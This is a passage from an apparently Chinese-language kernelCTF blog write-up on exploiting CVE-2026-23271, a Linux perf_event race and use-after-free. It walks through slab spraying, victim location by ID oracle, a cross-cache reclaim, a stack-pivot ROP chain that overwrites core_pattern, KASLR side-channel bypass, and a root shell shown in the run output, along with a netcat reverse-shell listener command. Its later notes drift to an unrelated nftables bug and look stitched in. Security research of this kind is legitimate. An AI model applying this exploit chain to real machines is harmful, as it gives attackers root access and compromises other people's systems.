3.  事件B占据事件A的slab slot → Worker返回用户态时 `perf_pending_task` 错误地对事件B执行 `put_event` → 事件B refcount减为0 → RCU释放事件B → 但spray线程仍持有事件B的fd → **悬垂FD**。

### 2-3. ID Oracle受害者定位

**核心问题**：在1024个spray事件中，精确定位被UAF释放的那一个。

**原理**：每个perf_event有内核分配的唯一单调递增ID，可通过 `ioctl(PERF_EVENT_IOC_ID)` 读取。

1.  **基线快照**：记录每个事件B的原始ID。
2.  **逐次探测**：每分配一个事件C，重新读取所有事件B ID；若某事件B的ID变化 → 事件C覆盖了该slot → 该fd是受害者。

```c
for each spray_b_fds[i]:
    ioctl(spray_b_fds[i], PERF_EVENT_IOC_ID, &current_id);
    if (current_id != spray_b_ids[i]):  // ID 发生变化
        victim_perf_fd = spray_b_fds[i];  // 悬垂 FD
```

### 2-4. 跨缓存攻击

**核心问题**： `perf_event` 使用专有slab（ `perf_event_cache` ），如何用可控的 `msg_msgseg` 回收？

**原理**：释放足够多的perf_event使slab页变空 → 刷新cpu_partial列表 → 空slab返还buddy分配器 → `msg_msgseg` （kmalloc-4k）从buddy分配的同一页中分配。

```
perf_event_cache slab (kmalloc-4k):
  ┌──────────┬──────────┬───┬──────────┐
  │ event[0] │ event[1] │...│ event[11]│  ← 12 个 0x520 字节对象
  └──────────┴──────────┴───┴──────────┘

释放后返回 buddy → 被 kmalloc-4k 重新分配 →

msg_msgseg 布局 (kmalloc-4k):
  ┌──────────────────────────────────────┐
  │ seg_header (8B) │ seg_payload (0x3F8B)│  ← 总计 0x400 字节
  └──────────────────────────────────────┘
```

### 2-5. Stack Pivot + ROP

**Stack Pivot原理**：

```c
_free_event() 中:
  if (event->destroy)
    event->destroy(event);  // ← 调用 destroy 函数指针

Gadget: push rbx; pop rsp; pop rbp; ret
         
执行效果:
  push rbx  → 将 event 地址压栈
  pop rsp   → rsp = event 地址 (栈被 pivot 到 event 内存)
  pop rbp   → rbp = *(event+0x0), rsp = event+0x8
  ret       → rip = *(event+0x8) → 跳转到 ROP 链第一条 gadget
```

**ROP链**： `pop rdi → core_pattern` → `pop rsi → 用户空间字符串` → `pop rdx → 22` → `_copy_from_user` → `pop rdi → 0x10000` → `msleep` 。覆写 `core_pattern = "|/proc/%P/fd/666 %P"` ，冻结内核线程给子进程时间检测并触发crash。

### 2-6. core_pattern提权链

**提权原理**：Linux的 `core_pattern` 支持以 `|` 开头的管道命令，进程崩溃时内核以 **root身份** 执行该命令， `%P` 展开为崩溃进程PID。

```c
// 子进程 crash() 中:
memfd = memfd_create("", 0);           // 匿名文件
sendfile(memfd, /proc/self/exe, 0, ...); // 复制 exploit 二进制
dup2(memfd, 666);                       // 绑定 fd 666
while (check_core() == 0) sleep(1);     // 轮询 core_pattern
*(size_t *)0 = 0;                       // SIGSEGV → 触发 coredump

// 内核以 root 执行 |/proc/<PID>/fd/666 <PID>
// exploit 以 root 重新运行 (argc > 1):
pidfd_open(pid) + pidfd_getfd → 接管 stdin/stdout/stderr
system("cat /flag");
```

### 2-7. KASLR绕过

-   **Intel版本**：基于Prefetch侧信道扫描 `[0xffffffff81000000, 0xffffffffD0000000)` （步长16MB），寻找时延最小点（缓存命中=内核已加载），7次独立采样Boyer-Moore投票。
-   **通用版本** （默认）：扫描 `[0xffffffff81000000, 0xffffffffc0000000)` （步长2MB），11项滑动窗口总时延最大区域，7次投票。
-   **CI环境**：使用libxdk中的 `leak_kaslr_base()` 。

### 2-8. 关键常量

| 常量  | 值   | 说明  |
| --- | --- | --- |
| `PERF_EVENT_SIZE` | `0x520` | perf_event结构体大小 |
| `OBJS_PER_SLAB` | `12` | 每slab页perf_event数 |
| `SPRAY_B_COUNT` | `0x400` (1024) | spray事件B线程数 |
| `SPRAY_C_COUNT` | `0x80` (128) | 探测事件C数 |
| `DRAIN_COUNT` | `0x20` (32) | drain事件数 |
| `MSG_SPRAY_COUNT` | `0x180` (384) | msg队列数 |
| `MSG_SEG_SIZE` | `0x400` | msg_msgseg分段大小 |
| `MSG_SEG_HEADER_SZ` | `8` | msg_msgseg header大小 |
| `TP_FIXED_FILTER_TERMS` | `240` | filter表达式项数 |
| `TP_TAINT_WARN_MASK` | `512` | TAINT_WARN bit值 |

## 3\. 漏洞利用过程

### 3-1. 环境配置

**依赖：kernelXDK**

exploit使用 [kernelXDK](https://github.com/google/kernel-research) （libxdk）解耦目标信息与exploit逻辑：

-   `TargetDb` + `AutoDetectTarget()` 自动识别目标内核
-   `GetSymbolOffset()` 解析 `msleep` 、 `_copy_from_user` 、 `core_pattern` 、ROP gadgets
-   `GetFieldOffset()` 解析 `perf_event` 各字段偏移
-   `RopChain::Add()` 构建KASLR修正的ROP链

**编译exploit**：

```bash
g++ -static -pthread -I/path/to/kernelXDK/include ./exploit.cpp -o ./exploit -lxdk
```

### 3-2. exploit执行流程

#### 阶段0：初始化

```c
main()
  → setrlimit(RLIMIT_NOFILE, 0xf000)     // 增大文件描述符上限
  → membarrier(REGISTER_PRIVATE_EXPEDITED) // 注册 membarrier
  → AutoDetectTarget()                     // kernelXDK 目标检测
  → bypass_kaslr()                         // KASLR 侧信道绕过
  → fork() → crash()                       // 子进程等待提权
  → setup_msg_queues()                     // 创建 0x180 个 IPC 消息队列
  → pthread_create(T1~T5)                  // 启动 5 个线程
```

#### 阶段1：Slab布局与竞态触发

```c
// T1: tp_worker_thread()
// [1-1] Slab 布局
drain_fds[0..0x3f] = perf_event_open(...)  // drain 耗尽活跃 slab
total_fds[0..335] = perf_event_open(...)   // 填充 28 个 slab 页
// 通过 ID 选择目标: (PADDINGS+1)*OBJS_PER_SLAB + 2 的位置

// [1-2] 多轮次竞态尝试
for round in [1, 2]:
  for attempt in [1, tries_per_round]:
    tp_prepare_target_slot_for_attempt()   // 释放上次残留事件
    tp_run_one_attempt():
      // Worker 子线程: 创建事件 A → futex_wait (触发 tracepoint)
      // Closer 子线程: close(fd) → 轮询 taint → 打开 spray gate
    if (taint_after & 512) != (taint_before & 512):
      // WARN 命中 → 打开 spray gate
      break
```

#### 阶段2：堆喷Reclaim

```c
// T4: sprayer_thread()
// 预创建 1024 个 spray 线程，在 barrier 等待
// Gate 打开后：
tp_spin_delay_ns(70ms)          // Gate 释放延迟
pthread_barrier_wait()          // 释放所有 spray 线程
// Phase A (128): 立即分配 perf_event (事件 B)
// Phase B (896): 错开 500ns 步进分配
// → 事件 B 可能占据事件 A 的 slab slot
// futex_wait 返回 → perf_pending_task → put_event(事件 B) → 悬垂 FD
write(sync_pipe, 'C')           // 通知 Locator
```

#### 阶段3：受害者定位

```c
// T5: locate_victim_event()
// [3-1] ID 基线建立
for each spray_b_fds[i]:
  ioctl(fd, PERF_EVENT_IOC_ID, &spray_b_ids[i])

// [3-2] 逐次探测 (最多 10 轮 × 128 个事件 C)
for pass in [1, 10]:
  for k in [1, 128]:
    tmp_probe_fd = perf_event_open(...)
    for each spray_b_fds[i]:
      if current_id != spray_b_ids[i]:
        victim_perf_fd = spray_b_fds[i]  // 找到受害者
        break
```

#### 阶段4：跨缓存攻击

```c
// cross_cache_attack()
// [4-1] 释放 EMPTY_SLABS×OBJS_PER_SLAB 的 perf_event
// [4-2] 分配+释放 32 个 flush 事件 (刷新 cpu_partial)
// [4-3] 驱逐 12 个 slab 末尾对象 (返还 buddy)
// [4-4] user_synchronize_rcu() + usleep(50ms)
// [4-5] spray_tagged_payload(): 向 0x180 个队列发送印章消息
```

#### 阶段5：ROP触发

```c
// locate_and_leak()
// [5-1] ID Oracle 读取
ioctl(victim_perf_fd, PERF_EVENT_IOC_ID, &id_val)
victim_msg_idx = (id_val >> 32) - 1
event_offset = (id_val & 0xFFFFFFFF) + MSG_SEG_HEADER_SZ - off_event_id

// [5-2] 构建伪造 perf_event + ROP 链
// [5-3] 邻居段喷洒 (Stage 2, 0x40 次)
// [5-4] 受害者段喷洒 (Stage 3, 0x20 次)
// [5-5] close(victim_perf_fd)
//   → _free_event → event->destroy → push rbx; pop rsp; pop rbp; ret
//   → Stack Pivot → ROP 链
//   → _copy_from_user 覆写 core_pattern
//   → msleep 冻结
```

#### 阶段6：提权

```c
// crash 子进程检测 core_pattern 变化后:
*(size_t *)0 = 0   // SIGSEGV → coredump
// 内核以 root 执行 |/proc/<PID>/fd/666 <PID>
// → pidfd_getfd 接管 stdio → cat /flag → 重启
```

### 3-3. 实际运行输出

```yaml
[+] Running on target: kernelctf lts-6.12.69
[*] Using kernel base 0xffffffff81000000
[+] forking process for core_pattern exp later
[+] Fork crash child pid is 285
[*] Setting up 384 message queues...
[*] Config: Objs/Slab=12, Target Slabs=28, Base ID=1234
[+] layout target selected: idx=146 fd=156 id=1524
[+] race profile base: event=577 mode=1 filter=240 ...
[+] race round 1/2 start profile=A tries=4000 ...
[+] WARN hit at round=1 profile=A attempt=1823 futex_state=wake_ok warn_seen_stage=1 spray_gate_opened=1
[+] WARN->spray_first_alloc delta_ns=72345678 (72.346 ms) first_idx=0
[*] spray baseline ready: valid_ids=1024/1024
[+] FOUND VICTIM! Index: 567, FD: 723, overwrite by FD: 890
[+] Original ID: 2345, Victim Event ID: 3456
[+] Oracle Hit! Victim Msg Index: 42, Event ID Offset: 0x1a8
[+] Phase 1: Freeing & Draining Slabs...
[-] Flushing Active Slab (Force Unfreeze)...
[+] Step 3: Evicting cpu_partial to flush empty slabs...
[+] Waiting for RCU grace period...
[+] Step 4: Starting Double UAF Sequence...
[+] kernelXDK payload built (1312 bytes, ROP chain 88 bytes)
[+] Freeing Neighbor Segments...
[+] Spraying Stage 2 (Neighbors)...
[+] Freeing Victim Segment 42...
[+] Spraying Stage 3 (Victim)...
[+] [!!!] Triggering perf_release (ROP)...
[+] Exploit triggered successfully! Master process exiting...
Root shell !!
uid=0(root) gid=0(root) groups=0(root)
Congratulations, you find the flag!
```

### 3-4. 内核WARNING日志

exploit成功触发竞态后，dmesg中可见如下WARNING（这是预期行为，作为竞态成功的oracle）：

```yaml
[ 1234.567890] WARNING: CPU: 0 PID: 279 at kernel/events/core.c:9876 __perf_event_overflow+0x2d4/0x350
[ 1234.567890] Modules linked in:
...
[ 1234.567890] Call Trace:
[ 1234.567890]  <TASK>
[ 1234.567890]  perf_swevent_event+0x9b/0x160
[ 1234.567890]  perf_tp_event+0x28f/0x600
[ 1234.567890]  perf_trace_buf_submit+0x33/0x50
[ 1234.567890]  perf_syscall_enter+0x2be/0x310
[ 1234.567890]  syscall_trace_enter.constprop.0+0x1a7/0x210
[ 1234.567890]  do_syscall_64+0x181/0x1c0
[ 1234.567890]  entry_SYSCALL_64_after_hwframe+0x76/0x7e
```

## 4\. 利用技术总结

### 4-1. 竞态窗口扩展技术

| 技术  | 参数  | 作用  |
| --- | --- | --- |
| 240-term filter表达式 | `(common_pid==-1[0-9]\\|\\|...240项...\\|common_pid>=0)` | 延长 `filter_match_preds` 计算时间（~us），增大refcount归零概率 |
| futex_wait阻塞 | `FUTEX_WAIT` timeout=2000ms | 触发 `schedule()` → RCU静默期，加速 `free_event_rcu` 回调 |
| CPU亲和性绑定 | Worker→CPU0, Closer→CPU1 | 确保两个关键路径在不同CPU并发执行 |
| RT调度优先级 | Closer SCHED_FIFO prio=70 | Closer可抢占CPU，确保close操作及时执行 |
| `membarrier(MEMBARRIER_CMD_GLOBAL)` | 多处调用 | 用户态强制RCU宽限期推进 |
| 精确纳秒级延迟 | `tp_spin_delay_ns()` 自旋循环 | 精确控制close时序（POST_CLOSE_GRACE=100us, WAKE_DELAY=800us） |
| 双Profile分级策略 | A: 100ms hold/4000次, B: 160ms hold/12000次 | 容错机制: Profile A优先，失败后回退到更大窗口的Profile B |

### 4-2. Closer多级Wake策略

| 阶段  | 描述  | 参数  |
| --- | --- | --- |
| **Wake Attempt 1** | 不修改futex_word直接唤醒 | 1次  |
| **Wake Retries** | 间隔50us重试 | 最多10次 |
| **Late Grace** | 额外等待800us后重试 | LATE_WAKE_GRACE_NS |
| **Late Taint Poll** | 再次轮询taint（最多50ms） | step=200us |
| **Wake Extend** | 50ms内持续重试 | gap=100us |
| **Fallback** | 修改futex_word=1强制触发 | store1_fallback |

### 4-3. 内存操纵技术

| 技术  | 实现细节 |
| --- | --- |
| **精确slab布局** | drain(0x40) → total(336个) → ID定位(PADDINGS+1个slab后的第2个对象) |
| **堆喷Reclaim** | Phase A(128立即) + Phase B(896错开, 64 lane×500ns) 分阶段spray |
| **ID Oracle探测** | 基线快照(≥64有效ID) → 逐次分配事件C(≤128) → 检测ID变化 → 最多10轮 |
| **跨缓存攻击** | 释放slab → flush(32个) → 驱空(12个slab) → RCU → msg_msgseg reclaim |
| **印章编码** | `(msg_idx << 32) \\| byte_offset` 填充整个payload, 每个8字节位置唯一可识别 |
| **双段喷洒** | 邻居段同时写prev/next偏移，受害者段写精确偏移 |

### 4-4. 伪造perf_event关键字段

| 字段  | 偏移  | 设定值 | 目的  |
| --- | --- | --- | --- |
| `destroy` | 0x3b8 | `push rbx; pop rsp; pop rbp; ret` | Stack Pivot入口 |
| `id` | 0x3d8 | (被msg_msgseg印章覆盖) | ID Oracle数据源 |
| `refcount` | 0x238 | 1   | 确保 `_free_event` 路径被激活 |
| `ctx` / `rb` / `prog` / `cgrp` / `addr_filters` | 各偏移 | 0   | 跳过各自cleanup路径 |
| `pmu` | 0x098 | `core_pattern` 地址 | 通过unaccount_event检查 |

## 5\. 测试截图

![succeed](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/b60b0b3b5275ac10.png)

## 6\. 常用命令

**[libmnl](https://www.netfilter.org/pub/libmnl/) / [libnftl](https://www.netfilter.org/pub/libnftnl/) 安装**：

```bash
$ sudo apt-get install libcap2-bin bzip2 make pkg-config        # 安装 setcap/bzip2/make/pkg-config
$ tar   -jxvf    xx.tar.bz2
$ ./configure --prefix=/usr && make     # libmnl / libnftl
$ sudo make install
```

**[liburing](https://github.com/axboe/liburing) 安装** （本次exp不需要安装liburing）

```bash
# 安装 liburing   生成 liburing.a / liburing.so.2.2
$ make
$ sudo make install
```

**常用命令**：

```bash
# 另起一个console连进去，监听端口，若提权成功则反弹shell
$ nc -lvnp 4444
# ssh连接与测试
$ ssh -p 10021 hi@localhost             # password: lol
$ ./exploit

# 编译exp
$ make CFLAGS="-I /home/hi/lib/libnftnl-1.2.2/include"
$ gcc -static ./get_root.c -o ./get_root
$ gcc -no-pie -static -pthread ./exploit.c -o ./exploit

# scp 传文件
$ scp -P 10021 ./exploit hi@localhost:/home/hi      # 传文件
$ scp -P 10021 hi@localhost:/home/hi/trace.txt ./   # 下载文件
$ scp -P 10021 ./exploit.c ./get_root.c ./exploit ./get_root  hi@localhost:/home/hi
```

**问题**：原来的 ext4文件系统空间太小，很多包无法安装，现在换syzkaller中的 `stretch.img` 试试。

```bash
# 服务端添加用户
$ useradd hi && echo lol | passwd --stdin hi
# ssh连接
$ sudo chmod 0600 ./stretch.id_rsa
$ ssh -i stretch.id_rsa -p 10021 -o "StrictHostKeyChecking no" root@localhost
$ ssh -p 10021 hi@localhost
# 问题: Host key verification failed.
# 删除ip对应的相关rsa信息即可登录 $ sudo nano ~/.ssh/known_hosts
# https://blog.csdn.net/ouyang_peng/article/details/83115290
```

**ftrace调试**：注意，QEMU启动时需加上 `no_hash_pointers` 启动选项，否则打印出来的堆地址是hash之后的值。trace中只要用 `%p` 打印出来的数据都会被hash，所以可以修改 [TP_printk()](https://elixir.bootlin.com/linux/v5.15/source/include/trace/events/kmem.h#L134) 处输出时的格式符， `%p` -> `%lx` 。

```bash
# host端, 需具备root权限
cd /sys/kernel/debug/tracing
echo 1 > events/kmem/kmalloc/enable
echo 1 > events/kmem/kmalloc_node/enable
echo 1 > events/kmem/kfree/enable

# ssh 连进去执行 exploit

cat /sys/kernel/debug/tracing/trace > /home/hi/trace.txt

# 下载 trace
scp -P 10021 hi@localhost:/home/hi/trace.txt ./     # 下载文件

# 记录函数调用 (参考 https://blog.csdn.net/panhewu9919/article/details/103114321)
# (1) 挂载 debugfs
$ mount -t debugfs none /sys/kernel/debug
# (2) 配置 ftrace，以追踪sys_write为例
echo function_graph > /sys/kernel/debug/tracing/current_tracer
# echo sys_write > /sys/kernel/debug/tracing/set_graph_function  # 指定追踪syscall
echo 1 > /sys/kernel/debug/tracing/tracing_on
# 执行write操作（比如运行echo命令）
echo 0 > /sys/kernel/debug/tracing/tracing_on
cat /sys/kernel/debug/tracing/trace > trace_output.txt

/sys/kernel/debug/tracing # echo 0 > /proc/sys/kernel/ftrace_enabled 
/sys/kernel/debug/tracing # echo 0 > tracing_on
/sys/kernel/debug/tracing # echo function_graph > current_tracer 
# /sys/kernel/debug/tracing # echo __do_fault > set_graph_function
/sys/kernel/debug/tracing # echo 1 > /proc/sys/kernel/ftrace_enabled
/sys/kernel/debug/tracing # echo 1 > tracing_on
/sys/kernel/debug/tracing # echo 0 > tracing_on
/sys/kernel/debug/tracing # cat /sys/kernel/debug/tracing/trace > /home/hi/trace_output.txt
```

### 6-1. exp说明

[libnl](https://www.infradead.org/~tgr/libnl/) —— Netlink交互封装库，包含 `nlmsg_alloc()` / `nlmsg_put()` 等函数。

安装 [libnl](https://www.infradead.org/~tgr/libnl/) ：

```bash
$ tar -xvf ./libnl-xx.tar.gz
$ ./configure --prefix=/usr && make
$ sudo make install
```

### 6-2. idea

**ROP链的组装问题**：例如将 `$RSI` 指向的地址处的指针赋值给 `$RSP` ，作者原先是通过两次 `leave;ret` 将 `$RBP` 指向的地址处的指针赋值给 `$RSP` 。尝试了很多种方法，详见 代码分析.md。

**poc触发漏洞**：本漏洞只会造成释放后引用 `nft_object->use--` ，如果不KASAN插桩的话，不会造成崩溃。这一点和CVE-2023-4004漏洞的Double-Free效果不同。在不源码插桩的情况下，需改进QEMU进行内存监控。

**漏洞挖掘模式提取**：这里的问题是，对于 `nft_object->use` 引用计数的加和减不平衡，导致UAF。参加代码分析 9/11，CVE-2023-4569和错误处理路径上的新漏洞（可惜已经修复，触发poc可参见 `test.c` ，6.1.42未修复版本 [nft_add_set_elem()](https://elixir.bootlin.com/linux/v6.1.42/source/net/netfilter/nf_tables_api.c#L6577) ，调用的是 `nft_set_elem_destroy()` ；对应6.1.43已修复版本 [nft_add_set_elem()](https://elixir.bootlin.com/linux/v6.1.43/source/net/netfilter/nf_tables_api.c#L6575) ，调用的是 `nf_tables_set_elem_destroy()` ）可作为案例。

### 6-3. 下载KCTF环境

```bash
# 下载证书
$ openssl s_client -connect kernelctf.vrp.ctfcompetition.com:1337 -showcerts </dev/null 2>/dev/null | sed -n '/-----BEGIN CERTIFICATE-----/,/-----END CERTIFICATE-----/p' > server_cert.pem
# 连进去
$ socat - ssl:kernelctf.vrp.ctfcompetition.com:1337,cafile=server_cert.pem
# 获取目标内核信息，可访问链接直接下载
Kernel image (bzImage): https://storage.googleapis.com/kernelctf-build/releases/cos-121-18867.294.134/bzImage
Kernel image (vmlinux): https://storage.googleapis.com/kernelctf-build/releases/cos-121-18867.294.134/vmlinux.gz
Kernel config: https://storage.googleapis.com/kernelctf-build/releases/cos-121-18867.294.134/.config
  -> derived from COS config: https://storage.googleapis.com/kernelctf-build/releases/cos-121-18867.294.134/lakitu_defconfig
Source code info: https://storage.googleapis.com/kernelctf-build/releases/cos-121-18867.294.134/COMMIT_INFO

# 下载源码
# 先下载该目标的commit信息文件
wget https://storage.googleapis.com/kernelctf-build/releases/cos-113-18244.521.98/COMMIT_INFO
# 查看文件内容   这个文件会包含精确的git commit hash和内核版本信息
cat COMMIT_INFO
# COS内核基于Chromium OS的kernel分支
git clone https://chromium.googlesource.com/chromiumos/third_party/kernel
cd kernel
# 切换到COMMIT_INFO中指定的commit
git checkout <commit_hash>
```

### 6-4. gadget查找

**gadget地址范围**：只有 `0xffffffff81000000->0xffffffff82400000` 范围内的gadget才是可执行的，且是运行时存在的。

```c
(remote) gef➤  maintenance info sections
Exec file: `/home/john/Desktop/tmp/linux-6.6.75/vmlinux', file type elf64-x86-64.
 [0]      0xffffffff81000000->0xffffffff82400000 at 0x00200000: .text ALLOC LOAD READONLY CODE HAS_CONTENTS
 [1]      0xffffffff82400000->0xffffffff82aeef06 at 0x01600000: .rodata ALLOC LOAD DATA HAS_CONTENTS
 [2]      0xffffffff82aeef10->0xffffffff82af2b40 at 0x01ceef10: .pci_fixup ALLOC LOAD READONLY DATA HAS_CONTENTS
 [3]      0xffffffff82af2b40->0xffffffff82af2bb8 at 0x01cf2b40: .tracedata ALLOC LOAD READONLY DATA HAS_CONTENTS
```

**特殊gadget**：

-   结尾是 jmp 的gadget也可以使用，因其可能跳转到ret。
    
    ```c
    // jmp 0xffffffff821d5820 也可以用
    (remote) gef➤  x /10i __x86_return_thunk
       0xffffffff821d5820 <__x86_return_thunk>:    ret 
    
    // add rax, rxx
    0xffffffff81063535 : add rax, rdi ; xor ecx, ecx ; xor edi, edi ; jmp 0xffffffff821d5820         // 非常好！！！
    0xffffffff810d168f : add rax, rsi ; xor edx, edx ; xor esi, esi ; xor edi, edi ; jmp 0xffffffff821d5820
    ```
    
-   `swapgs` gadget搜索技巧。 `swapgs_restore_regs_and_return_to_usermode` 中包含一条 `swapgs` ，最终直接会执行到 `iretq` 。
    

```c
// 0xffffffff8260123e <common_interrupt_return+206>:    iretq
uint64_t iretq_addr_offset;

// 0xffffffff82601488 <paranoid_entry+152>:     swapgs             // 这个gadget虽然没有ret，但是在执行很多条之后还是会ret
// 0xffffffff8260148b <paranoid_entry+155>:     lfence
// 0xffffffff8260148e <paranoid_entry+158>:     jmp    0xffffffff826014be <paranoid_entry+206>
uint64_t swapgs_ret_addr_offset;
```

## 参考

CVE-2026-23271

### 文档信息

-   本文作者： [bsauce](https://bsauce.github.io/)
-   本文链接： [https://bsauce.github.io/2026/05/29/CVE-2026-23271/](https://bsauce.github.io/2026/05/29/CVE-2026-23271/)
-   版权声明：自由转载-非商用-非衍生-保持署名（ [创意共享3.0许可证](http://creativecommons.org/licenses/by-nc-nd/3.0/deed.zh) ）
